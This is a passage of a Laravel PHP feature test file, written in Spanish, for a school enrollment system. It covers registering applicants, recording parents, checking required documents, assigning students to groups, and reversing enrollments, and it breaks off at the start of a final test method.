<?php

namespace Tests\Feature;

use App\Models\Rol;
use App\Models\SolicitudInscripcion;
use App\Models\User;
use App\Support\Documentos;
use Database\Seeders\DatosIniciales;
use Illuminate\Foundation\Testing\RefreshDatabase;
use Illuminate\Support\Facades\DB;
use Inertia\Testing\AssertableInertia as Assert;
use PhpOffice\PhpSpreadsheet\Cell\DataType;
use PhpOffice\PhpSpreadsheet\IOFactory;
use PhpOffice\PhpSpreadsheet\Worksheet\Worksheet;
use Tests\TestCase;

class InscritosTest extends TestCase
{
    use RefreshDatabase;

    private SolicitudInscripcion $solicitud;

    protected function setUp(): void
    {
        parent::setUp();

        foreach (['anios_lectivos', 'grados', 'parentescos'] as $tabla) {
            ['columnas' => $columnas, 'filas' => $filas] = json_decode(file_get_contents(DatosIniciales::archivo($tabla)), true);
            DB::table($tabla)->insert(array_map(fn ($fila) => array_combine($columnas, $fila), $filas));
        }

        // La solicitud entra por el formulario público, igual que en producción.
        $this->post('/inscripcion', [
            'primer_nombre' => 'Sara', 'segundo_nombre' => '', 'primer_apellido' => 'Gómez', 'segundo_apellido' => 'Rentería',
            'sexo' => 'F', 'pais_nacimiento' => 'Colombia', 'ciudad_nacimiento' => 'Cali', 'fecha_nacimiento' => '2014-03-12',
            'tipo_documento' => 'T.I.', 'numero_documento' => '1109555001', 'ciudad_expedicion' => 'Cali',
            'grado_id' => (string) DB::table('grados')->where('numero', 7)->value('id'),
            'jornada' => 'Mañana', 'tipo_sangre' => 'O+', 'sisben' => '1', 'eps' => 'Emssanar', 'grupo_etnico' => 'Mestizo', 'discapacidad' => '',
            'direccion' => 'Calle 73 # 7M-18', 'barrio' => 'Alfonso López', 'telefono_1' => '3001234567', 'telefono_2' => '3950011',
            'correo' => 'familia@correo.com',
            'acudiente_primer_nombre' => 'Martha', 'acudiente_segundo_nombre' => '', 'acudiente_primer_apellido' => 'Rentería',
            'acudiente_segundo_apellido' => 'Mier', 'acudiente_fecha_nacimiento' => '1986-07-02', 'acudiente_numero_documento' => '67000408',
            'acudiente_ciudad_expedicion' => 'Cali', 'acudiente_parentesco' => 'Madre', 'acudiente_misma_direccion' => true, 'acudiente_telefono_1' => '3187184003',
            'acudiente_telefono_2' => '3950011', 'acudiente_correo' => 'acudiente@correo.com', 'autorizacion_datos' => true,
        ])->assertSessionHasNoErrors();

        $this->solicitud = SolicitudInscripcion::firstOrFail();
    }

    /** Madre = la acudiente (datos copiados); padre sin datos conocidos. */
    private function padres(array $madre = [], array $padre = []): array
    {
        return [
            'madre' => array_merge([
                'situacion' => 'registrado', 'es_acudiente' => true,
                'primer_nombre' => 'Martha', 'segundo_nombre' => '', 'primer_apellido' => 'Rentería', 'segundo_apellido' => 'Mier',
                'tipo_documento' => 'C.C.', 'numero_documento' => '67.000.408', 'fecha_nacimiento' => '1986-07-02',
                'telefono' => '318 718 4003', 'correo' => '', 'ocupacion' => 'Comerciante',
                'direccion' => 'Calle 73 # 7M-18', 'barrio' => 'Alfonso López',
            ], $madre),
            'padre' => array_merge([
                'situacion' => 'desconocido', 'es_acudiente' => true, 'primer_nombre' => 'Quedó escrito',
            ], $padre),
        ];
    }

    public function test_solo_con_sesion()
    {
        $this->get('/inscritos')->assertRedirect('/login');
        $this->put("/inscritos/{$this->solicitud->id}/padres", $this->padres())->assertRedirect('/login');
        $this->assertDatabaseCount('padres', 0);
    }

    public function test_la_lista_muestra_los_pendientes_y_el_menu_los_cuenta()
    {
        $this->actingAs(User::factory()->create())
            ->get('/inscritos')
            ->assertOk()
            ->assertInertia(fn (Assert $page) => $page
                ->component('inscritos/index')
                ->where('estado', 'pendiente')
                ->where('inscritosPendientes', 1)
                ->has('inscritos', 1)
                ->where('inscritos.0.primer_nombre', 'Sara')
                ->where('inscritos.0.parentesco', 'Madre')
                ->where('inscritos.0.padres', []));
    }

    public function test_la_lista_trae_la_ficha_lateral_del_elegido()
    {
        $usuario = User::factory()->create();

        // Sin ?ver= no hay ficha; con ?ver= llega la misma que en la página del inscrito.
        $this->actingAs($usuario)
            ->get('/inscritos')
            ->assertInertia(fn (Assert $page) => $page->where('detalle', null)->where('inscritos.0.grado_numero', 7));

        $this->actingAs($usuario)
            ->get("/inscritos?ver={$this->solicitud->id}")
            ->assertOk()
            ->assertInertia(fn (Assert $page) => $page
                ->component('inscritos/index')
                ->where('detalle.solicitud.id', $this->solicitud->id)
                ->where('detalle.solicitud.acudiente_parentesco', 'Madre')
                ->where('detalle.padres', []));
    }

    public function test_la_ficha_trae_los_datos_del_formulario()
    {
        $this->actingAs(User::factory()->create())
            ->get("/inscritos/{$this->solicitud->id}")
            ->assertOk()
            ->assertInertia(fn (Assert $page) => $page
                ->component('inscritos/show')
                ->where('solicitud.acudiente_parentesco', 'Madre')
                ->where('solicitud.acudiente_fecha_nacimiento', '1986-07-02')
                ->where('solicitud.grado', DB::table('grados')->where('numero', 7)->value('nombre'))
                ->where('padres', []));
    }

    public function test_guarda_madre_y_padre_y_se_puede_corregir()
    {
        $usuario = User::factory()->create();

        $this->actingAs($usuario)
            ->put("/inscritos/{$this->solicitud->id}/padres", $this->padres())
            ->assertSessionHasNoErrors()
            ->assertRedirect();

        $this->assertDatabaseHas('padres', [
            'solicitud_inscripcion_id' => $this->solicitud->id,
            'parentesco' => 'madre',
            'situacion' => 'registrado',
            'es_acudiente' => true,
            'numero_documento' => '67000408', // sin puntos
            'telefono' => '3187184003',
            'ocupacion' => 'Comerciante',
            'registrado_por' => $usuario->id,
        ]);
        // "Desconocido" no guarda nombre ni queda como acudiente aunque lo envíen.
        $this->assertDatabaseHas('padres', [
            'parentesco' => 'padre', 'situacion' => 'desconocido', 'es_acudiente' => false, 'primer_nombre' => null,
        ]);

        // Guardar otra vez corrige, no duplica.
        $this->actingAs($usuario)->put("/inscritos/{$this->solicitud->id}/padres", $this->padres(padre: [
            'situacion' => 'registrado', 'es_acudiente' => false,
            'primer_nombre' => 'Carlos', 'primer_apellido' => 'Gómez', 'telefono' => '3100000000',
            'direccion' => 'Calle 73 # 7M-18', 'barrio' => 'Alfonso López', // viven juntos: la misma
        ]))->assertSessionHasNoErrors();

        $this->assertDatabaseCount('padres', 2);
        $this->assertSame(2, DB::table('padres')->where('direccion', 'Calle 73 # 7M-18')->where('barrio', 'Alfonso López')->count());
        $this->assertDatabaseHas('padres', ['parentesco' => 'padre', 'situacion' => 'registrado', 'primer_nombre' => 'Carlos']);

        $this->actingAs($usuario)->get('/inscritos')
            ->assertInertia(fn (Assert $page) => $page->where('inscritos.0.padres', ['madre', 'padre']));
    }

    public function test_con_datos_exige_nombre_y_apellido()
    {
        $this->actingAs(User::factory()->create())
            ->put("/inscritos/{$this->solicitud->id}/padres", $this->padres(madre: [
                'es_acudiente' => false, 'primer_nombre' => '', 'primer_apellido' => '', 'numero_documento' => '12', 'direccion' => '',
            ]))
            ->assertSessionHasErrors(['madre.primer_nombre', 'madre.primer_apellido', 'madre.numero_documento', 'madre.direccion']);

        $this->assertDatabaseCount('padres', 0);
    }

    /** Dos grupos de Séptimo (el grado que pidió la familia) y uno de Octavo, en el año activo. */
    private function grupos(): array
    {
        foreach (['instituciones', 'sedes'] as $tabla) {
            ['columnas' => $columnas, 'filas' => $filas] = json_decode(file_get_contents(DatosIniciales::archivo($tabla)), true);
            DB::table($tabla)->insert(array_map(fn ($fila) => array_combine($columnas, $fila), $filas));
        }
        $anio = SolicitudInscripcion::anioLectivoActivoId();
        $sede = DB::table('sedes')->value('id');
        $grado = fn (int $numero) => DB::table('grados')->where('numero', $numero)->value('id');
        $grupo = fn (int $numero, int $n) => DB::table('grupos')->insertGetId([
            'anio_lectivo_id' => $anio, 'sede_id' => $sede, 'grado_id' => $grado($numero), 'numero' => $n,
            'codigo' => "{$numero}-{$n}", 'jornada' => 'Mañana', 'cupos_proyectados' => 34,
        ]);

        return ['7-1' => $grupo(7, 1), '7-2' => $grupo(7, 2), '8-1' => $grupo(8, 1)];
    }

    public function test_guardar_los_padres_lleva_a_los_documentos()
    {
        $this->actingAs(User::factory()->create())
            ->put("/inscritos/{$this->solicitud->id}/padres", $this->padres())
            ->assertRedirect("/inscritos/{$this->solicitud->id}/documentos");
    }

    public function test_la_lista_de_documentos_es_la_de_bachillerato_o_la_de_primaria()
    {
        $usuario = User::factory()->create();

        // 7.º: bachillerato, sin carné de vacunas y con las notas del grado anterior (6.º) hacia atrás.
        $this->actingAs($usuario)
            ->get("/inscritos/{$this->solicitud->id}/documentos")
            ->assertOk()
            ->assertInertia(fn (Assert $page) => $page
                ->component('inscritos/documentos')
                ->where('nivel', 'bachillerato')
                ->has('requisitos', 7)
                ->where('requisitos.1.nombre', 'Fotocopia de la tarjeta de identidad del estudiante')
                ->where('requisitos.2.nombre', 'Certificados de notas de 6.º y de todos los grados anteriores')
                ->where('requisitos.2.noAplica', true)
                ->where('requisitos.3.ayuda', 'EPS registrada: Emssanar.')
                ->where('registro', null));

        // Transición usa la de primaria: con carné de vacunas.
        $this->solicitud->forceFill([
            'grado_id' => DB::table('grados')->where('numero', 0)->value('id'),
            'tipo_documento' => 'R.C.',
        ])->save();
        $this->actingAs($usuario)
            ->get("/inscritos/{$this->solicitud->id}/documentos")
            ->assertInertia(fn (Assert $page) => $page
                ->where('nivel', 'primaria')
                ->has('requisitos', 8)
                ->where('requisitos.1.nombre', 'Fotocopia del registro civil del estudiante')
                ->where('requisitos.2.nombre', 'Certificado de notas del último grado aprobado')
                ->where('requisitos.4.clave', 'vacunas'));

        // A 6.º, el grado anterior es 5.º; a 11.º, 10.º.
        foreach ([6 => '5.º', 11 => '10.º'] as $entra => $anterior) {
            $this->solicitud->forceFill(['grado_id' => DB::table('grados')->where('numero', $entra)->value('id')])->save();
            $this->actingAs($usuario)
                ->get("/inscritos/{$this->solicitud->id}/documentos")
                ->assertInertia(fn (Assert $page) => $page
                    ->where('requisitos.2.nombre', "Certificados de notas de {$anterior} y de todos los grados anteriores"));
        }
    }

    public function test_marca_los_documentos_y_sigue_al_grupo_aunque_falten()
    {
        $usuario = User::factory()->create();

        $this->actingAs($usuario)
            ->put("/inscritos/{$this->solicitud->id}/documentos", [
                'documentos' => ['fotos' => 'entregado', 'simat' => 'no_aplica', 'eps' => null],
            ])
            ->assertSessionHasNoErrors()
            ->assertRedirect("/inscritos/{$this->solicitud->id}/grupo");

        $this->solicitud->refresh();
        $this->assertSame(['fotos' => 'entregado', 'simat' => 'no_aplica'], $this->solicitud->documentos);
        $this->assertSame($usuario->id, $this->solicitud->documentos_por);
        $this->assertNotNull($this->solicitud->documentos_en);

        // La ficha dice cuántos están listos y cuáles faltan.
        $this->actingAs($usuario)
            ->get("/inscritos/{$this->solicitud->id}")
            ->assertInertia(fn (Assert $page) => $page
                ->where('documentos.listos', 2)
                ->where('documentos.total', 7)
                ->has('documentos.faltan', 5)
                ->where('documentos.faltan.0', 'Fotocopia de la tarjeta de identidad del estudiante'));
    }

    public function test_solo_acepta_documentos_de_su_lista_y_no_aplica_donde_corresponde()
    {
        $usuario = User::factory()->create();
        $url = "/inscritos/{$this->solicitud->id}/documentos";

        // El carné de vacunas es de primaria: en 7.º no está en la lista.
        $this->actingAs($usuario)->put($url, ['documentos' => ['vacunas' => 'entregado']])->assertSessionHasErrors('documentos');
        // Las fotos no pueden ser "no aplica".
        $this->actingAs($usuario)->put($url, ['documentos' => ['fotos' => 'no_aplica']])->assertSessionHasErrors('documentos.fotos');

        $this->assertNull($this->solicitud->fresh()->documentos);
    }

    public function test_el_paso_del_grupo_muestra_los_grupos_del_grado_con_su_ocupacion()
    {
        $this->grupos();

        $this->actingAs(User::factory()->create())
            ->get("/inscritos/{$this->solicitud->id}/grupo")
            ->assertOk()
            ->assertInertia(fn (Assert $page) => $page
                ->component('inscritos/grupo')
                ->where('gradoNumero', 7)
                ->has('grupos', 2)
                ->where('grupos.0.codigo', '7-1')
                ->where('grupos.0.cupos', 34)
                ->where('matricula', null));
    }

    public function test_matricular_crea_el_estudiante_el_acudiente_y_la_matricula()
    {
        $grupos = $this->grupos();
        $usuario = User::factory()->create();
        $this->actingAs($usuario)->put("/inscritos/{$this->solicitud->id}/padres", $this->padres());

        $this->actingAs($usuario)
            ->post("/inscritos/{$this->solicitud->id}/matricular", ['grupo_id' => $grupos['7-2']])
            ->assertSessionHasNoErrors()
            ->assertRedirect('/inscritos');

        $estudiante = DB::table('estudiantes')->where('numero_documento', '1109555001')->first();
        $this->assertSame('Gómez Rentería Sara', $estudiante->nombre_completo);
        $this->assertSame('Emssanar', $estudiante->eps);

        $matricula = DB::table('matriculas')->where('estudiante_id', $estudiante->id)->first();
        $this->assertSame($grupos['7-2'], (int) $matricula->grupo_id);
        $this->assertSame('nuevo', $matricula->condicion);
        $this->assertSame('activo', $matricula->estado);

        $acudiente = DB::table('acudientes')->where('numero_documento', '67000408')->first();
        $this->assertSame('Martha Rentería Mier', $acudiente->nombre_completo);
        $this->assertDatabaseHas('estudiante_acudiente', [
            'estudiante_id' => $estudiante->id, 'acudiente_id' => $acudiente->id,
            'parentesco_id' => DB::table('parentescos')->where('nombre', 'Madre')->value('id'), 'es_principal' => true,
        ]);
        $this->assertSame(2, DB::table('padres')->where('estudiante_id', $estudiante->id)->count());
        $this->assertDatabaseHas('barrios', ['nombre' => 'Alfonso López']);

        $solicitud = $this->solicitud->fresh();
        $this->assertSame(SolicitudInscripcion::APROBADA, $solicitud->estado);
        $this->assertSame($matricula->id, (int) $solicitud->matricula_id);
        $this->assertSame($usuario->id, (int) $solicitud->revisada_por);

        // La ficha del inscrito ya dice dónde quedó.
        $this->actingAs($usuario)
            ->get("/inscritos/{$this->solicitud->id}")
            ->assertInertia(fn (Assert $page) => $page->where('matricula.grupo', '7-2'));
    }

    public function test_los_documentos_que_faltaron_se_ven_y_se_marcan_desde_la_ficha_del_estudiante()
    {
        $grupos = $this->grupos();
        $usuario = User::factory()->create();
        $this->actingAs($usuario)->put("/inscritos/{$this->solicitud->id}/padres", $this->padres());
        // Trajo solo las fotos y la cédula del acudiente.
        $this->actingAs($usuario)->put("/inscritos/{$this->solicitud->id}/documentos", ['documentos' => ['fotos' => 'entregado', 'cedula_acudiente' => 'entregado']]);
        $this->actingAs($usuario)->post("/inscritos/{$this->solicitud->id}/matricular", ['grupo_id' => $grupos['7-2']])->assertSessionHasNoErrors();
        $estudiante = (int) DB::table('estudiantes')->where('numero_documento', '1109555001')->value('id');

        // Lo recibido en Inscritos pasó a la matrícula.
        $this->actingAs($usuario)->get("/estudiantes/{$estudiante}")
            ->assertInertia(fn (Assert $page) => $page
                ->where('documentos.lista', fn ($l) => collect($l)->whereNull('estado')->count() === collect($l)->count() - 2
                    && collect($l)->firstWhere('clave', 'fotos')['estado'] === 'entregado'));

        // Llegaron los demás: se marcan desde la ficha y quedan también en la inscripción.
        $todos = collect(Documentos::para($this->solicitud->fresh()))->mapWithKeys(fn ($d) => [$d['clave'] => 'entregado'])->all();
        $this->actingAs($usuario)->from("/estudiantes?ver={$estudiante}")
            ->put("/estudiantes/{$estudiante}/documentos", ['documentos' => $todos])
            ->assertRedirect("/estudiantes?ver={$estudiante}");

        $this->actingAs($usuario)->get("/estudiantes/{$estudiante}")
            ->assertInertia(fn (Assert $page) => $page->where('documentos.lista', fn ($l) => collect($l)->every(fn ($d) => $d['estado'] === 'entregado')));
        $this->assertSame($todos, $this->solicitud->fresh()->documentos);
    }

    public function test_un_estudiante_del_excel_tambien_tiene_sus_documentos()
    {
        $grupo = DB::table('grupos')->where('id', $this->grupos()['7-1'])->first();
        $id = DB::table('estudiantes')->insertGetId(['tipo_documento' => 'T.I.', 'numero_documento' => '99887766', 'nombre_completo' => 'Prueba Uno', 'created_at' => now(), 'updated_at' => now()]);
        DB::table('matriculas')->insert(['estudiante_id' => $id, 'anio_lectivo_id' => $grupo->anio_lectivo_id, 'grado_id' => $grupo->grado_id, 'grupo_id' => $grupo->id,
            'sede_id' => $grupo->sede_id, 'condicion' => 'antiguo', 'estado' => 'activo', 'created_at' => now(), 'updated_at' => now()]);
        $usuario = User::factory()->create();

        // Sin inscripción: la lista de bachillerato, sin nada marcado.
        $this->actingAs($usuario)->get("/estudiantes/{$id}")
            ->assertInertia(fn (Assert $page) => $page
                ->where('documentos.lista', fn ($l) => collect($l)->count() === 7 && collect($l)->every(fn ($d) => $d['estado'] === null))
                ->where('documentos.registro', null));

        $this->actingAs($usuario)->put("/estudiantes/{$id}/documentos", ['documentos' => ['fotos' => 'entregado', 'simat' => 'no_aplica']])->assertSessionHasNoErrors();
        $this->actingAs($usuario)->put("/estudiantes/{$id}/documentos", ['documentos' => ['vacunas' => 'entregado']])->assertSessionHasErrors('documentos');
        $this->actingAs($usuario)->put("/estudiantes/{$id}/documentos", ['documentos' => ['fotos' => 'no_aplica']])->assertSessionHasErrors('documentos.fotos');

        $this->actingAs($usuario)->get("/estudiantes/{$id}")
            ->assertInertia(fn (Assert $page) => $page
                ->where('documentos.lista', fn ($l) => collect($l)->firstWhere('clave', 'simat')['estado'] === 'no_aplica'
                    && collect($l)->whereNotNull('estado')->count() === 2)
                ->where('documentos.registro.por', $usuario->name));
    }

    public function test_sin_matricula_no_hay_documentos()
    {
        $id = DB::table('estudiantes')->insertGetId(['tipo_documento' => 'T.I.', 'numero_documento' => '99887766', 'nombre_completo' => 'Prueba Uno', 'created_at' => now(), 'updated_at' => now()]);

        $this->actingAs(User::factory()->create())->get("/estudiantes/{$id}")
            ->assertInertia(fn (Assert $page) => $page->where('documentos', null));
    }

    public function test_no_se_matricula_sin_padres_en_otro_grado_ni_dos_veces()
    {
        $grupos = $this->grupos();
        $usuario = User::factory()->create();
        $matricular = fn (int $grupo) => $this->actingAs($usuario)->post("/inscritos/{$this->solicitud->id}/matricular", ['grupo_id' => $grupo]);

        $matricular($grupos['7-1'])->assertSessionHasErrors(['grupo_id' => 'Primero completa los datos de la madre y el padre.']);

        $this->actingAs($usuario)->put("/inscritos/{$this->solicitud->id}/padres", $this->padres());
        $matricular($grupos['8-1'])->assertSessionHasErrors(['grupo_id' => 'Ese grupo no es del grado que pidió la familia.']);
        $this->assertDatabaseCount('matriculas', 0);

        $matricular($grupos['7-1'])->assertSessionHasNoErrors();
        $matricular($grupos['7-2'])->assertSessionHasErrors(['grupo_id' => 'Esta inscripción ya fue revisada.']);
        $this->assertDatabaseCount('matriculas', 1);
    }

    /** El estudiante de la inscripción ya estuvo en el colegio este año, con este estado. */
    private function yaMatriculadoEsteAnio(string $estado, string $grupo): int
    {
        $grupos = $this->grupos();
        $estudiante = DB::table('estudiantes')->insertGetId(['tipo_documento' => 'T.I.', 'numero_documento' => '1109555001', 'nombre_completo' => 'Gómez Sara',
            'created_at' => now(), 'updated_at' => now()]);
        $g = DB::table('grupos')->find($grupos[$grupo]);

        return DB::table('matriculas')->insertGetId(['estudiante_id' => $estudiante, 'anio_lectivo_id' => $g->anio_lectivo_id, 'grado_id' => $g->grado_id,
            'grupo_id' => $g->id, 'sede_id' => $g->sede_id, 'condicion' => 'antiguo', 'estado' => $estado,
            'fecha_retiro' => $estado === 'activo' ? null : '2026-05-19', 'motivo_retiro' => $estado === 'activo' ? null : 'Se va del país',
            'observaciones' => 'Del Excel.', 'created_at' => now(), 'updated_at' => now()]);
    }

    public function test_quien_se_retiro_este_anio_y_vuelve_reactiva_su_matricula()
    {
        $matricula = $this->yaMatriculadoEsteAnio('retirado', '7-1');
        $usuario = User::factory()->create();
        $this->actingAs($usuario)->put("/inscritos/{$this->solicitud->id}/padres", $this->padres());

        // El paso del grupo lo avisa antes.
        $this->actingAs($usuario)->get("/inscritos/{$this->solicitud->id}/grupo")
            ->assertInertia(fn (Assert $page) => $page->where('matriculaExistente.estado', 'retirado')->where('matriculaExistente.grupo', '7-1'));

        $this->actingAs($usuario)->post("/inscritos/{$this->solicitud->id}/matricular", ['grupo_id' => DB::table('grupos')->where('codigo', '7-2')->value('id')])
            ->assertSessionHasNoErrors();

        // La misma matrícula, activa otra vez en el grupo elegido y sin el retiro; no se crea otra.
        $this->assertSame(1, DB::table('matriculas')->count());
        $m = DB::table('matriculas')->find($matricula);
        $this->assertSame('activo', $m->estado);
        $this->assertSame('7-2', DB::table('grupos')->where('id', $m->grupo_id)->value('codigo'));
        $this->assertNull($m->fecha_retiro);
        $this->assertNull($m->motivo_retiro);
        $this->assertStringContainsString("Volvió por el formulario de inscripción (solicitud {$this->solicitud->id})", $m->observaciones);
        $this->assertDatabaseHas('novedades_matricula', ['matricula_id' => $matricula, 'tipo' => 'habilitada', 'estado_anterior' => 'retirado', 'estado_nuevo' => 'activo']);
        $this->assertSame($matricula, (int) $this->solicitud->fresh()->matricula_id);
        $this->assertSame(SolicitudInscripcion::APROBADA, $this->solicitud->fresh()->estado);
    }

    public function test_quien_estaba_cancelado_en_otro_grado_vuelve_a_un_ciclo_sin_chocar_su_numero_de_ficha()
    {
        // Estaba en 7-1 con la ficha 5 y quedó cancelado; en el grado del ciclo otro ya tiene la ficha 5.
        $matricula = $this->yaMatriculadoEsteAnio('cancelado', '7-1');
        DB::table('matriculas')->where('id', $matricula)->update(['consecutivo' => 5]);
        $g = DB::table('grupos')->where('codigo', '7-1')->first();
        $undecimo = DB::table('grados')->where('numero', 11)->value('id');
        $cicloVI = DB::table('grupos')->insertGetId(['anio_lectivo_id' => $g->anio_lectivo_id, 'sede_id' => $g->sede_id, 'grado_id' => $undecimo,
            'numero' => 1, 'codigo' => 'Ciclo VI', 'jornada' => 'Sabatina', 'cupos_proyectados' => 25]);
        $otro = DB::table('estudiantes')->insertGetId(['tipo_documento' => 'T.I.', 'numero_documento' => '1109555999', 'nombre_completo' => 'Otro Estudiante']);
        DB::table('matriculas')->insert(['estudiante_id' => $otro, 'anio_lectivo_id' => $g->anio_lectivo_id, 'grado_id' => $undecimo, 'grupo_id' => $cicloVI,
            'sede_id' => $g->sede_id, 'condicion' => 'antiguo', 'estado' => 'activo', 'consecutivo' => 5]);
        $usuario = User::factory()->create();
        $this->actingAs($usuario)->put("/inscritos/{$this->solicitud->id}/padres", $this->padres());

        // El paso del grupo ofrece los ciclos aparte, aunque la familia haya pedido séptimo.
        $this->actingAs($usuario)->get("/inscritos/{$this->solicitud->id}/grupo")->assertInertia(fn (Assert $page) => $page
            ->where('grupos', fn ($x) => collect($x)->pluck('codigo')->sort()->values()->all() === ['7-1', '7-2'])
            ->where('ciclos', fn ($x) => collect($x)->pluck('codigo')->all() === ['Ciclo VI']));

        // Se matricula en el Ciclo VI: misma matrícula, en Undécimo, jornada sabatina y sin la ficha 5 (se renumera al imprimir).
        $this->actingAs($usuario)->post("/inscritos/{$this->solicitud->id}/matricular", ['grupo_id' => $cicloVI])->assertSessionHasNoErrors();
        $m = DB::table('matriculas')->find($matricula);
        $this->assertSame(['activo', $cicloVI, $undecimo, 'Sabatina', null], [$m->estado, (int) $m->grupo_id, (int) $m->grado_id, $m->jornada, $m->consecutivo]);

        // Un grupo regular de otro grado sigue sin poderse.
        $otra = $this->solicitud->replicate();
        $otra->forceFill(['numero_documento' => '1109555777', 'estado' => SolicitudInscripcion::PENDIENTE, 'matricula_id' => null])->save();
        $this->actingAs($usuario)->put("/inscritos/{$otra->id}/padres", $this->padres());
        $this->actingAs($usuario)->post("/inscritos/{$otra->id}/matricular", ['grupo_id' => DB::table('grupos')->where('codigo', '8-1')->value('id')])
            ->assertSessionHasErrors(['grupo_id' => 'Ese grupo no es del grado que pidió la familia.']);
    }

    public function test_quien_vuelve_a_su_mismo_grado_conserva_su_numero_de_ficha()
    {
        $matricula = $this->yaMatriculadoEsteAnio('retirado', '7-1');
        DB::table('matriculas')->where('id', $matricula)->update(['consecutivo' => 7]);
        $usuario = User::factory()->create();
        $this->actingAs($usuario)->put("/inscritos/{$this->solicitud->id}/padres", $this->padres());
        $this->actingAs($usuario)->post("/inscritos/{$this->solicitud->id}/matricular", ['grupo_id' => DB::table('grupos')->where('codigo', '7-2')->value('id')])
            ->assertSessionHasNoErrors();
        $this->assertSame(7, (int) DB::table('matriculas')->where('id', $matricula)->value('consecutivo'));
    }

    public function test_quien_ya_esta_activo_este_anio_no_se_matricula_otra_vez()
    {
        $this->yaMatriculadoEsteAnio('activo', '7-1');
        $usuario = User::factory()->create();
        $this->actingAs($usuario)->put("/inscritos/{$this->solicitud->id}/padres", $this->padres());

        $this->actingAs($usuario)->get("/inscritos/{$this->solicitud->id}/grupo")
            ->assertInertia(fn (Assert $page) => $page->where('matriculaExistente.estado', 'activo'));
        $this->actingAs($usuario)->post("/inscritos/{$this->solicitud->id}/matricular", ['grupo_id' => DB::table('grupos')->where('codigo', '7-2')->value('id')])
            ->assertSessionHasErrors(['grupo_id' => 'Ya está matriculado y activo este año en 7-1. Búscalo en Estudiantes.']);
        $this->assertSame(1, DB::table('matriculas')->count());
        $this->assertSame(SolicitudInscripcion::PENDIENTE, $this->solicitud->fresh()->estado);
    }

    public function test_se_puede_matricular_en_el_anio_siguiente()
    {
        $grupos = $this->grupos();
        $usuario = User::factory()->create();
        $this->actingAs($usuario)->put("/inscritos/{$this->solicitud->id}/padres", $this->padres());
        // El año siguiente ya creado (planeado), con un grupo de Séptimo.
        $actual = DB::table('anios_lectivos')->where('id', SolicitudInscripcion::anioLectivoActivoId())->value('anio');
        $siguiente = DB::table('anios_lectivos')->where('anio', $actual + 1)->value('id')
            ?? DB::table('anios_lectivos')->insertGetId(['anio' => $actual + 1, 'estado' => 'planeado']);
        $g = DB::table('grupos')->find($grupos['7-1']);
        $grupoSiguiente = DB::table('grupos')->insertGetId(['anio_lectivo_id' => $siguiente, 'sede_id' => $g->sede_id, 'grado_id' => $g->grado_id,
            'numero' => 3, 'codigo' => '7-3', 'jornada' => 'Mañana', 'cupos_proyectados' => 34]);

        // La pantalla ofrece los dos años; pidiendo el siguiente, salen sus grupos.
        $this->actingAs($usuario)->get("/inscritos/{$this->solicitud->id}/grupo")
            ->assertInertia(fn (Assert $page) => $page->where('anio', $actual)->has('anios', 2));
        $this->actingAs($usuario)->get("/inscritos/{$this->solicitud->id}/grupo?anio=".($actual + 1))
            ->assertInertia(fn (Assert $page) => $page->where('anio', $actual + 1)->where('grupos', fn ($l) => collect($l)->pluck('codigo')->all() === ['7-3']));

        $this->actingAs($usuario)->post("/inscritos/{$this->solicitud->id}/matricular", ['grupo_id' => $grupoSiguiente])->assertSessionHasNoErrors();

        $matricula = DB::table('matriculas')->first();
        $this->assertSame($siguiente, (int) $matricula->anio_lectivo_id);
        $this->assertSame($grupoSiguiente, (int) $matricula->grupo_id);
        $this->assertSame($siguiente, $this->solicitud->fresh()->anio_lectivo_id, 'la inscripción queda en el año en que se matriculó');

        // Un año que ya pasó no se acepta.
        $viejo = DB::table('anios_lectivos')->where('estado', 'cerrado')->value('id')
            ?? DB::table('anios_lectivos')->insertGetId(['anio' => $actual - 5, 'estado' => 'cerrado']);
        $grupoViejo = DB::table('grupos')->insertGetId(['anio_lectivo_id' => $viejo, 'sede_id' => $g->sede_id, 'grado_id' => $g->grado_id,
            'numero' => 9, 'codigo' => '7-9', 'jornada' => 'Mañana', 'cupos_proyectados' => 34]);
        $otra = SolicitudInscripcion::create([...collect($this->solicitud->getAttributes())->except(['id', 'estado', 'matricula_id', 'revisada_por', 'revisada_en'])->all(),
            'numero_documento' => '1109555777']);
        $this->actingAs($usuario)->put("/inscritos/{$otra->id}/padres", $this->padres());
        $this->actingAs($usuario)->post("/inscritos/{$otra->id}/matricular", ['grupo_id' => $grupoViejo])
            ->assertSessionHasErrors('grupo_id');
    }

    public function test_devolver_a_inscritos_deshace_la_matricula()
    {
        $grupos = $this->grupos();
        $usuario = User::factory()->create();
        $this->actingAs($usuario)->put("/inscritos/{$this->solicitud->id}/padres", $this->padres());
        $this->actingAs($usuario)->put("/inscritos/{$this->solicitud->id}/documentos", ['documentos' => ['registro_civil' => 'recibido']]);
        $this->actingAs($usuario)->post("/inscritos/{$this->solicitud->id}/matricular", ['grupo_id' => $grupos['7-2']])->assertSessionHasNoErrors();
        $estudiante = DB::table('estudiantes')->where('numero_documento', '1109555001')->value('id');

        // Desde la ficha del estudiante se ve de qué inscripción vino.
        $this->actingAs($usuario)->get("/estudiantes?ver={$estudiante}")
            ->assertInertia(fn (Assert $page) => $page->where('detalle.inscripcion', $this->solicitud->id));

        $this->actingAs($usuario)->post("/inscritos/{$this->solicitud->id}/devolver")
            ->assertSessionHasNoErrors()
            ->assertRedirect("/inscritos?ver={$this->solicitud->id}");

        $this->assertSame(0, DB::table('matriculas')->count());
        $solicitud = $this->solicitud->fresh();
        $this->assertSame(SolicitudInscripcion::PENDIENTE, $solicitud->estado);
        $this->assertNull($solicitud->matricula_id);
        $this->assertNull($solicitud->revisada_por);
        $this->assertSame(0, DB::table('padres')->whereNotNull('estudiante_id')->count(), 'la madre y el padre vuelven a la inscripción');
        $this->assertSame(2, DB::table('padres')->where('solicitud_inscripcion_id', $solicitud->id)->count());

        // Y se puede matricular otra vez, en el grupo correcto.
        $this->actingAs($usuario)->post("/inscritos/{$this->solicitud->id}/matricular", ['grupo_id' => $grupos['7-1']])->assertSessionHasNoErrors();
        $m = DB::table('matriculas')->first();
        $this->assertSame([$grupos['7-1'], 'nuevo'], [(int) $m->grupo_id, $m->condicion]);
        $this->assertSame(2, DB::table('padres')->where('estudiante_id', $estudiante)->count());

        // Una pendiente no tiene nada que devolver.
        $this->actingAs($usuario)->post("/inscritos/{$this->solicitud->id}/devolver")->assertSessionHasNoErrors();
        $this->actingAs($usuario)->post("/inscritos/{$this->solicitud->id}/devolver")
            ->assertSessionHasErrors(['devolver' => 'Esta inscripción no tiene una matrícula que deshacer.']);
    }

    public function test_devolver_al_que_volvia_deja_su_matricula_como_estaba()
    {
